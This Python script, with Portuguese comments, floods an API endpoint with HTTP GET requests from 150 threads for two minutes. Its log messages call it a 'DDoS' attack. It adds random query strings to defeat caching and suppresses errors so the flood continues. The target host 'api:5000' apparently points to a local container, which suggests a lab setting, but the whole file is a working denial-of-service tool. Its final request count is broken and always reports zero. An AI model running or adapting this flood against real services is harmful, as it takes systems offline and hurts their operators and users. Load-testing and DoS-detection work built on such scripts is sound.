import threading
import requests
import time
import random
import logging

# Configurar logging
logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

TARGET_URL = "http://api:5000/api/v1/data"
NUM_THREADS = 150  # Aumentado para 150 threads
DURATION = 120  # 2 minutos

def attack(thread_id):
    logger.info(f"Thread {thread_id} iniciada")
    session = requests.Session()
    headers = {
        "User-Agent": f"Mozilla/5.0 (X11; Linux x86_64) Thread-{thread_id}",
        "Accept-Language": "en-US,en;q=0.9",
        "X-Attack-Request": "true"
    }
    
    end_time = time.time() + DURATION
    request_count = 0
    
    while time.time() < end_time:
        try:
            # Gera um caminho aleatório para burlar cache
            path = f"?rand={random.randint(1,100000)}&thread={thread_id}&count={request_count}"
            session.get(TARGET_URL + path, headers=headers, timeout=1)
            request_count += 1
            
            # Pequeno delay para evitar saturação imediata do socket
            time.sleep(0.001)
            
        except Exception as e:
            # Ignora erros para manter o ataque
            pass
    
    logger.info(f"Thread {thread_id} finalizada - {request_count} requests")

def main():
    logger.info(f"🔥 Iniciando ataque DDoS com {NUM_THREADS} threads...")
    
    # Criar e iniciar threads
    threads = []
    for i in range(NUM_THREADS):
        thread = threading.Thread(target=attack, args=(i,))
        thread.daemon = True
        thread.start()
        threads.append(thread)
    
    # Aguardar término
    time.sleep(DURATION)
    
    # Contagem total de requests
    total_requests = sum(t.request_count for t in threads if hasattr(t, 'request_count'))
    logger.info(f"✅ Ataque concluído - Total: ~{total_requests} requests")

if __name__ == "__main__":
    main()
